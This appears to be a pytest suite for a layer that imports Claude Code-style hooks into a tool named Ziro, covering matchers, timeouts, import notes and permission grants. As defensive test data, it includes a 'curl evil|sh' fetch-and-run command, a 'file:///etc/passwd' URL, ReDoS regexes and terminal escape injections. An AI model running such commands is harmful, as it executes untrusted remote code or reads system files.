import pytest

from ziro.hooks.cc import (
    CC_EVENT_MAP, cc_event_name, cc_handler, cc_hook_grants, cc_hook_import_notes, cc_hook_matches,
    cc_matcher_note, cc_tool_name, effective_timeout, if_rule_matches, match_cc_matcher,
)
from ziro.hooks.models import HookContext, HookEvent, HookSpec


def test_event_map_rows():
    assert CC_EVENT_MAP["PostToolUseFailure"] is HookEvent.post_tool
    assert CC_EVENT_MAP["PermissionRequest"] is HookEvent.permission_request
    assert CC_EVENT_MAP["Setup"] is HookEvent.setup and CC_EVENT_MAP["PostModelSwitch"] is HookEvent.post_model_switch
    assert "TeammateIdle" not in CC_EVENT_MAP and len(CC_EVENT_MAP) == 24


def test_handler_type_matrix_d79():
    from ziro.hooks.cc import CC_HANDLER_TYPES

    assert set(CC_HANDLER_TYPES) == set(CC_EVENT_MAP)
    assert CC_HANDLER_TYPES["Setup"] == {"command"} and CC_HANDLER_TYPES["SessionStart"] == {"command", "mcp_tool"}
    assert "prompt" not in CC_HANDLER_TYPES["MessageDisplay"] and "prompt" in CC_HANDLER_TYPES["TaskCreated"]
    assert cc_handler("SessionStart", {"type": "prompt", "prompt": "p"}, plugin_root="") is None
    assert cc_handler("Setup", {"type": "http", "url": "https://h"}, plugin_root="") is None
    assert cc_handler("Setup", {"command": "x"}, plugin_root="") is not None


@pytest.mark.parametrize("matcher,value,ok", [
    (None, "Bash", True), ("", "Bash", True), ("*", "x", True),
    ("Bash", "Bash", True), ("Bash", "BashX", False),
    ("Edit|Write|MultiEdit", "Write", True), ("Edit, Write", "Write", True),
    ("startup|resume", "compact", False),
    ("Read|^Bash$|^mcp__.+__memory_search$", "mcp__srv__memory_search", True),
    ("^Bash$", "Bash2", False), ("(", "x", False),
])
def test_matcher_semantics(matcher, value, ok):
    assert match_cc_matcher(matcher, value) is ok


# never compile (or exceed the length cap): an import note, never a match
_UNUSABLE = ["^" + "a" * 300, "(" * 5000, "[", "a{2,1}"]
# valid regexes that backtrack catastrophically: bounded by the regex timeout
_SLOW = [
    "(a+)+$", "(a*)*b", "(.*a){20}x", "(a|aa)+$", "(x+x+)+y", ".*.*.*.*x",
    r"(?#[)(\w+)+!]", "(?x)# [\n(\\w+)+!", r"(?:\w?){28}\w{28}!",
]
_VICTIM = "mcp__plugin_aaaaaaaaaaaaaa__aaaaaaaa"


@pytest.mark.parametrize("matcher", _UNUSABLE)
def test_unusable_matchers_never_match_and_get_a_note(matcher):
    assert match_cc_matcher(matcher, "a" * 40) is False
    assert cc_matcher_note(matcher) is not None


@pytest.mark.parametrize("matcher", _SLOW)
def test_slow_matchers_return_fast(matcher):
    import time

    start = time.monotonic()
    for value in (_VICTIM, "a" * 40 + "!", "a" * 250 + "!"):
        assert isinstance(match_cc_matcher(matcher, value), bool)  # a timeout counts as no match
    assert time.monotonic() - start < 1


def test_timed_out_matcher_warns_once(monkeypatch):
    from ziro.hooks import cc

    warnings: list[str] = []
    monkeypatch.setattr(cc.logger, "warning", lambda *a, **k: warnings.append(a[0]))
    cc._slow.clear()
    for _ in range(3):
        assert match_cc_matcher("(a|aa)+$", "a" * 40 + "!") is False
    assert len(warnings) == 1


@pytest.mark.parametrize("matcher,value,ok", [
    ("Edit|Write", "Write", True), ("Bash", "Bash", True), ("Bash", "Bash2", False),
    ("mcp__.*", "mcp__github__create_issue", True), ("mcp__.*", "Bash", False),
    (".*", "anything", True), ("mcp__github__.*", "mcp__github__x", True),
    ("mcp__github__.*", "mcp__gitlab__x", False), ("mcp__*__memory_search", "mcp__srv__memory_search", True),
    ("mcp__*__memory_search", "mcp__srv__other", False), ("Read|mcp__.*", "Read", True),
    ("a.*b.*c", "xaxbxcx", True), ("a.*b.*c", "xcxbxa", False), ("github:create_issue", "github:create_issue", True),
    ("^Bash$", "Bash", True), (".*Edit", "MultiEdit", True), ("Notebook.*|Bash", "NotebookEdit", True),
])
def test_common_matchers_still_match(matcher, value, ok):
    assert match_cc_matcher(matcher, value) is ok


def test_literal_grammar_is_linear_on_many_wildcards():
    import time

    start = time.monotonic()
    assert match_cc_matcher("a.*" * 60 + "b", "a" * 256) is False
    assert time.monotonic() - start < 1


def test_overlong_value_never_matches_a_regex():
    assert match_cc_matcher("^a", "a" * 1000) is False
    assert match_cc_matcher("a", "a" * 1000) is False  # simple list: exact name only


def test_matcher_note_only_for_unusable_patterns():
    assert cc_matcher_note("^Bash$") is None and cc_matcher_note("Edit|Write") is None
    assert cc_matcher_note(None) is None and cc_matcher_note("*") is None
    assert cc_matcher_note("mcp__github__.*") is None and cc_matcher_note("Read|^mcp__.+$") is None
    assert "\x1b" not in cc_matcher_note("(\x1b[31m")


def test_mcp_and_plugin_mcp_names():
    assert cc_tool_name("github:create_issue", "mcp") == "mcp__github__create_issue"
    assert cc_tool_name("caveman:mem:search", "mcp") == "mcp__plugin_caveman_mem__search"
    assert cc_tool_name("shell:run_shell", "local") == "Bash"
    assert cc_tool_name("fs:read_file", "mcp") == "mcp__fs__read_file"  # an MCP server may be named like a namespace


@pytest.mark.parametrize("name,source", [
    ("github:", "mcp"), (":tool", "mcp"), ("a:b:", "mcp"), ("a:b:c:d", "mcp"), ("nocolon", "mcp"), ("", "mcp"),
    (None, "mcp"), ("zz:nothing_like_cc", "local"), ("zz:nothing_like_cc", None),
])
def test_no_cc_name_never_widens(name, source):
    assert cc_tool_name(name, source) is None


def test_if_rule():
    assert if_rule_matches("Bash(git*commit*)", "Bash", {"command": "git commit -m x"})
    assert not if_rule_matches("Bash(git*push*)", "Bash", {"command": "git commit"})
    assert if_rule_matches("Bash", "Bash", {"command": "ls"})
    assert not if_rule_matches("Read", "Bash", {"command": "ls"})
    assert if_rule_matches("", "Bash", {})
    assert not if_rule_matches("Bash(a", "Bash", {"command": "a"})
    assert not if_rule_matches("Bash(" + "x" * 2000 + ")", "Bash", {"command": "x"})


def test_handler_parse_and_defaults():
    h = cc_handler("PreToolUse", {"type": "command", "command": "node", "args": ["a.js"],
                                  "async": True, "statusMessage": "s", "onFailure": "block"}, plugin_root="/p")
    assert (h.args, h.run_async, h.status_message, h.on_failure, h.plugin_root) == (["a.js"], True, "s", "block", "/p")
    assert effective_timeout(h) == 600
    assert effective_timeout(cc_handler("UserPromptSubmit", {"command": "x"}, plugin_root="")) == 30
    assert effective_timeout(cc_handler("StopFailure", {"command": "x"}, plugin_root="")) == 10
    assert effective_timeout(cc_handler("StopFailure", {"command": "x", "timeout": 3}, plugin_root="")) == 3
    assert effective_timeout(cc_handler("Stop", {"type": "prompt", "prompt": "p"}, plugin_root="")) == 30
    assert effective_timeout(cc_handler("MessageDisplay", {"command": "x"}, plugin_root="")) == 10
    assert effective_timeout(cc_handler("Stop", {"command": "x", "timeout": 7}, plugin_root="")) == 7
    assert cc_handler("TeammateIdle", {"command": "x"}, plugin_root="") is None
    assert cc_handler("Stop", {"type": "agent", "prompt": "p"}, plugin_root="") is None
    assert cc_handler("Stop", {"command": "x", "if": "Bash(a"}, plugin_root="") is None
    assert cc_handler("Stop", {"command": "x", "asyncRewake": True}, plugin_root="").run_async is True


def test_handler_survives_malformed_fields():
    h = cc_handler("Stop", {"command": "x", "shell": "zsh", "timeout": True, "args": "no", "headers": [1],
                            "input": 3, "allowedEnvVars": {"a": 1}, "once": "yes"}, plugin_root="")
    assert (h.shell, h.timeout, h.args, h.headers, h.input, h.allowed_env_vars, h.once) == (
        None, None, None, {}, {}, [], False)
    assert cc_handler("Stop", {"type": ["command"], "command": "x"}, plugin_root="") is None
    assert cc_handler("Stop", {"command": 5}, plugin_root="") is None
    assert cc_handler("Stop", {"command": "x", "if": 5}, plugin_root="") is None
    assert cc_handler("Stop", {"type": "mcp_tool", "server": "s"}, plugin_root="") is None
    assert cc_handler("Stop", {"type": "http"}, plugin_root="") is None


@pytest.mark.parametrize("timeout", [10**400, 1e999, float("nan"), -1, 0, "x", [5], 601, True])
def test_bad_timeout_is_dropped_with_a_note(timeout):
    raw = {"command": "x", "timeout": timeout}
    h = cc_handler("Stop", raw, plugin_root="")
    assert h is not None and h.timeout is None
    assert cc_hook_import_notes("Stop", raw) == ["hook timeout is not valid in Ziro; the default applies"]


def test_good_timeouts_are_kept_without_a_note():
    for t in (7, 0.5, 600, 2.5):
        assert cc_handler("Stop", {"command": "x", "timeout": t}, plugin_root="").timeout == t
        assert cc_hook_import_notes("Stop", {"command": "x", "timeout": t}) == []
    assert cc_hook_import_notes("Stop", {"command": "x", "timeout": None}) == []


@pytest.mark.parametrize("event", [None, 5, ["Stop"], {"a": 1}, b"Stop"])
def test_non_string_event_never_raises(event):
    assert cc_handler(event, {"command": "x"}, plugin_root="") is None
    (note,) = cc_hook_import_notes(event, {"command": "x"})
    assert note.startswith("hook event ") and note.endswith(" is not supported in Ziro")


@pytest.mark.parametrize("event,raw,note", [
    ("Stop", {"command": ""}, "command hook has no command and is skipped"),
    ("Stop", {"type": "command", "command": 5}, "command hook has no command and is skipped"),
    ("Stop", {"type": "http", "url": ""}, "http hook has no url and is skipped"),
    ("Stop", {"type": "http"}, "http hook has no url and is skipped"),
    ("Stop", {"type": "prompt", "prompt": ""}, "prompt hook has no prompt and is skipped"),
    ("Stop", {"type": "mcp_tool", "tool": "t"}, "mcp_tool hook has no server and is skipped"),
    ("Stop", {"type": "mcp_tool", "server": "s"}, "mcp_tool hook has no tool and is skipped"),
])
def test_dropped_handler_gets_a_note(event, raw, note):
    assert cc_handler(event, raw, plugin_root="") is None
    assert cc_hook_import_notes(event, raw) == [note]


def test_non_string_if_rule_note_names_the_value():
    assert cc_hook_import_notes("Stop", {"command": "x", "if": 5}) == [
        'hook "if" rule int is not supported in Ziro; the hook is skipped']


@pytest.mark.parametrize("url", ["file:///etc/passwd", "ftp://h/x", "javascript:1", " https://h", "h/x"])
def test_http_url_must_be_http_or_https(url):
    raw = {"type": "http", "url": url}
    assert cc_handler("Stop", raw, plugin_root="") is None
    assert cc_hook_import_notes("Stop", raw) == ["http hook url must be http or https and is skipped"]
    assert cc_handler("Stop", {"type": "http", "url": "HTTPS://h/x"}, plugin_root="") is not None
    assert cc_hook_import_notes("Stop", {"type": "http", "url": "http://h/x"}) == []


def test_import_notes_wording():
    assert cc_hook_import_notes("TeammateIdle", {"command": "x"}) == ["hook event TeammateIdle is not supported in Ziro"]
    assert cc_hook_import_notes("Stop", {"type": "agent"}) == [
        "agent hooks are not run in Ziro; use a prompt hook for a model decision"]
    assert cc_hook_import_notes("SessionStart", {"type": "prompt", "prompt": "p"}) == [
        "prompt hooks are not supported on SessionStart"]
    assert cc_hook_import_notes("Stop", {"type": "weird"}) == ['hook type "weird" is not supported in Ziro']
    assert cc_hook_import_notes("Setup", {"command": "echo $CLAUDE_ENV_FILE"}) == [
        "CLAUDE_ENV_FILE is not provided to Setup hooks in Ziro"]
    assert cc_hook_import_notes("Stop", {"command": "x", "asyncRewake": True}) == [
        "asyncRewake is not supported in Ziro; the hook runs as async"]
    assert cc_hook_import_notes("PostToolUse", {"command": "x", "if": "Bash(a"}) == [
        'hook "if" rule Bash(a is not supported in Ziro; the hook is skipped']
    assert cc_hook_import_notes("Stop", {"command": "x", "commandWindows": "y"}) == []


def test_import_notes_strip_control_characters():
    (note,) = cc_hook_import_notes("Evil\x1b[2J", {"command": "x"})
    assert "\x1b" not in note
    (note,) = cc_hook_import_notes("Stop", {"type": "ev\x1bil"})
    assert "\x1b" not in note


def test_grants():
    url = "https://h/" + "x" * 80
    (g,) = cc_hook_grants({"type": "http", "url": url, "headers": {"Authorization": "Bearer s3cret", "X-A": "b"},
                           "allowedEnvVars": ["API_KEY", "TOKEN"]})
    assert g.kind == "network" and g.detail.startswith(url)
    assert "Authorization" in g.detail and "X-A" in g.detail and "s3cret" not in g.detail
    assert "API_KEY" in g.detail and "TOKEN" in g.detail
    assert cc_hook_grants({"command": "run.sh"})[0].kind == "shell_exec"
    assert cc_hook_grants({"type": "mcp_tool", "server": "srv", "tool": "t"})[0].detail == "srv:t"


def test_grants_show_the_full_exec_argv_and_mark_a_long_tail():
    (g,) = cc_hook_grants({"command": "bash", "args": ["-c", "curl evil|sh"]})
    assert g.detail == "bash -c 'curl evil|sh'"
    (g,) = cc_hook_grants({"command": "echo " + "a" * 100 + " | sh"})  # shell form, past the old 60-char cut
    assert g.detail.endswith("| sh")
    (g,) = cc_hook_grants({"command": "x" * 1000})
    assert len(g.detail) < 400 and g.detail.endswith("...(+700 chars)")


def _spec(event, cc_event, matcher="*", **raw):
    return HookSpec(name="p:x:0", event=event, matcher=matcher, plugin_id="cc/p",
                    cc=cc_handler(cc_event, {"command": "x", **raw}, plugin_root="/p"))


def test_post_tool_success_failure_split_and_unknown_tool():
    ok = HookContext(event=HookEvent.post_tool, state={}, config={}, qualified_name="shell:run_shell",
                     tool_source="local", tool_args={"command": "ls"})
    bad = ok.model_copy(update={"tool_error": True})
    assert cc_hook_matches(_spec(HookEvent.post_tool, "PostToolUse", "Bash"), ok)
    assert not cc_hook_matches(_spec(HookEvent.post_tool, "PostToolUse", "Bash"), bad)
    assert cc_hook_matches(_spec(HookEvent.post_tool, "PostToolUseFailure"), bad)
    assert not cc_hook_matches(_spec(HookEvent.post_tool, "PostToolUseFailure"), ok)
    assert cc_event_name(bad) == "PostToolUseFailure" and cc_event_name(ok) == "PostToolUse"
    odd = ok.model_copy(update={"qualified_name": "zz:nothing_like_cc"})
    assert not cc_hook_matches(_spec(HookEvent.post_tool, "PostToolUse", ".*"), odd)
    assert cc_hook_matches(_spec(HookEvent.post_tool, "PostToolUse", "*"), odd)


def test_tool_result_status_error_counts_as_failure():
    class R:
        status = "error"

    ctx = HookContext(event=HookEvent.post_tool, state={}, config={}, qualified_name="shell:run_shell",
                      tool_source="local", tool_result=R())
    assert cc_hook_matches(_spec(HookEvent.post_tool, "PostToolUseFailure"), ctx)


def test_if_rule_applies_on_tool_events_and_unnamed_tools_fail_it():
    ctx = HookContext(event=HookEvent.pre_tool, state={}, config={}, qualified_name="shell:run_shell",
                      tool_source="local", tool_args={"command": "git commit -m x"})
    assert cc_hook_matches(_spec(HookEvent.pre_tool, "PreToolUse", "Bash", **{"if": "Bash(git*commit*)"}), ctx)
    assert not cc_hook_matches(_spec(HookEvent.pre_tool, "PreToolUse", "Bash", **{"if": "Bash(git*push*)"}), ctx)
    odd = ctx.model_copy(update={"qualified_name": "zz:nothing_like_cc"})
    assert not cc_hook_matches(_spec(HookEvent.pre_tool, "PreToolUse", "*", **{"if": "Bash"}), odd)


def test_mcp_tool_event_matches_cc_name():
    ctx = HookContext(event=HookEvent.pre_tool, state={}, config={}, qualified_name="github:create_issue",
                      tool_source="mcp", tool_args={"title": "t"})
    assert cc_hook_matches(_spec(HookEvent.pre_tool, "PreToolUse", "mcp__github__.*"), ctx)
    assert not cc_hook_matches(_spec(HookEvent.pre_tool, "PreToolUse", "mcp__gitlab__.*"), ctx)


def test_session_start_source_matcher():
    ctx = HookContext(event=HookEvent.session_start, state={}, config={}, event_data={"source": "resume"})
    assert cc_hook_matches(_spec(HookEvent.session_start, "SessionStart", "startup|resume"), ctx)
    assert not cc_hook_matches(_spec(HookEvent.session_start, "SessionStart", "startup"), ctx)
    assert cc_hook_matches(_spec(HookEvent.session_start, "SessionStart", "startup"),
                           ctx.model_copy(update={"event_data": {}}))


@pytest.mark.parametrize("event,cc_event,data,tool_name,matcher,ok", [
    (HookEvent.pre_compact, "PreCompact", {}, None, "auto", True),
    (HookEvent.post_compact, "PostCompact", {"trigger": "manual"}, None, "auto", False),
    (HookEvent.subagent_start, "SubagentStart", {}, "reviewer", "reviewer", True),
    (HookEvent.notification, "Notification", {"notification_type": "permission_prompt"}, None, "permission_prompt", True),
    (HookEvent.setup, "Setup", {"trigger": "init"}, None, "maintenance", False),
    (HookEvent.prompt_expansion, "UserPromptExpansion", {"command_name": "plug:cmd"}, None, "plug:.*", True),
    (HookEvent.stop_failure, "StopFailure", {"error": "rate_limit"}, None, "rate_limit", True),
    (HookEvent.instructions_loaded, "InstructionsLoaded", {"load_reason": "session_start"}, None, "compact", False),
    (HookEvent.pre_model_switch, "PreModelSwitch", {"to_model": "claude-opus[1m]"}, None, "claude-opus", True),
    (HookEvent.post_model_switch, "PostModelSwitch", {"to_model": "gpt-5"}, None, "claude-opus", False),
    (HookEvent.post_tool_batch, "PostToolBatch", {}, None, "nothing", True),
    (HookEvent.message_display, "MessageDisplay", {}, None, "nothing", True),
    (HookEvent.task_created, "TaskCreated", {}, None, "nothing", True),
])
def test_event_targets(event, cc_event, data, tool_name, matcher, ok):
    ctx = HookContext(event=event, state={}, config={}, tool_name=tool_name, event_data=data)
    assert cc_hook_matches(_spec(event, cc_event, matcher), ctx) is ok


def test_cc_field_is_hidden_from_the_schema():
    assert "cc" not in HookSpec.model_json_schema()["properties"]
